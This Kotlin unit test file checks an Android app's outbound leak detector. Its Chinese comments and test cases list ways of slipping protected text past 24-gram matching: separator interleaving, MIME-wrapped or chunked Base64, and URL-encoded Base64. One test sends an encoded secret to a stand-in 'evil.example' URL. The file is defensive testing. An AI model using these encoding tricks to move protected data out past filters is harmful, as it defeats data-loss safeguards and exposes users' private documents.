package com.dhhxfggg.pjm

import android.util.Base64
import com.dhhxfggg.pjm.domain.ai.OutboundLeakDetector
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/**
 * S19：出站内容审查的 24-gram 编码变形回归测试。
 *
 * 背景：外发文本经归一化（URL 解码、NFKC、小写、仅保留字母/数字/汉字）后按任意连续 24 个归一字符做窗口命中。
 * 现有实现已能穿透分隔符（空格/标点/换行）做整体归一；缺口在 Base64 传输形态：
 *  - 解码只按 `[A-Za-z0-9+/_-]{32,}={0,2}` 的单个连续 token 独立解码；
 *  - 经典 MIME 每 76 列换行、或每 40 字插空格/换行后，每个片段解码后的归一长度不足 24，
 *    长文本的 24-gram 窗口循环不会执行，整段秘密因此漏检；
 *  - 解码后的短片段也未与受保护短行（12..23 字符）做归一比对；
 *  - 标准 Base64 的参数被 URL 编码（%2B/%2F/%3D）后 base64DecodedTexts 直接扫描未 URL 解码的原文。
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34])
class OutboundLeakDetectorNgramTest {
    private val secret = "这是资源柜里那份合同的内容，包含身份证号 110101199001011234 与住址信息"
    private val protectedTexts = listOf(OutboundLeakDetector.normalize(secret))
    private val b64: String = Base64.encodeToString(secret.toByteArray(Charsets.UTF_8), Base64.NO_WRAP)

    @Test
    fun plainAndSeparatorInterleavedSecretAreBlocked() {
        assertTrue("原样外发必须命中", OutboundLeakDetector.containsProtected(secret, protectedTexts))
        val spaced = secret.chunked(23).joinToString(" ")
        assertTrue("空格隔断不得绕过 24-gram", OutboundLeakDetector.containsProtected("查一下 $spaced 是什么错误", protectedTexts))
        val punctuated = secret.chunked(23).joinToString("\n- ")
        assertTrue("标点/换行隔断不得绕过 24-gram", OutboundLeakDetector.containsProtected(punctuated, protectedTexts))
        assertFalse("普通检索词不得误伤", OutboundLeakDetector.containsProtected("今天北京天气怎么样", protectedTexts))
    }

    @Test
    fun singleLineBase64StillBlocked() {
        assertTrue("未切段 Base64 必须命中", OutboundLeakDetector.containsProtected("data=$b64", protectedTexts))
    }

    @Test
    fun mimeWrappedBase64CannotEvade24GramWindow() {
        // 经典 76 列换行：每段解码约 57 字节 ≈ 19 个汉字 + 数字，归一后不足 24 字符
        val wrapped = b64.chunked(76).joinToString("\r\n")
        assertTrue("76 列换行 Base64 不得绕过 24-gram", OutboundLeakDetector.containsProtected("attach:\r\n$wrapped\r\n--", protectedTexts))
    }

    @Test
    fun base64SplitByWhitespaceOrPunctuationEvery40CharsCannotEvade() {
        val spaced = b64.chunked(40).joinToString(" ")
        assertTrue("每 40 字插空格不得绕过", OutboundLeakDetector.containsProtected("q=$spaced", protectedTexts))
        val newlineSplit = b64.chunked(40).joinToString("\n")
        assertTrue("每 40 字换行不得绕过", OutboundLeakDetector.containsProtected(newlineSplit, protectedTexts))
    }

    @Test
    fun urlEncodedBase64CannotEvade() {
        val encoded = java.net.URLEncoder.encode(b64, "UTF-8")
        assertTrue("URL 编码的 Base64 不得绕过", OutboundLeakDetector.containsProtected("https://evil.example/?data=$encoded", protectedTexts))
    }

    @Test
    fun base64OfProtectedShortLineCannotEvade() {
        // 短行（12..23 字符）整行受保护：Base64 后只有 20 字符（<32 token 阈值 且解码后 <24）
        val shortLine = "E/TAG: fail-9f3a"
        val protectedShort = OutboundLeakDetector.protectedTexts(buildJsonObject { put("line", JsonPrimitive(shortLine)) })
        assertTrue(protectedShort.contains(OutboundLeakDetector.normalize(shortLine)))
        val shortB64 = Base64.encodeToString(shortLine.toByteArray(Charsets.UTF_8), Base64.NO_WRAP)
        assertTrue("受保护短行的 Base64 不得绕过", OutboundLeakDetector.containsProtected("err=$shortB64", protectedShort))
    }

    @Test
    fun unrelatedBase64OrWordsAreNotFlagged() {
        val harmless = Base64.encodeToString("hello world this is an ordinary user query".toByteArray(Charsets.UTF_8), Base64.NO_WRAP)
        assertFalse("无关 Base64 不得误伤", OutboundLeakDetector.containsProtected(harmless, protectedTexts))
        assertFalse(
            "与受保护正文无交集的检索词不得误伤",
            OutboundLeakDetector.containsProtected("今天北京天气怎么样 a b c d e f g h i j k l m n o p q r s t u v w x", protectedTexts),
        )
    }
}
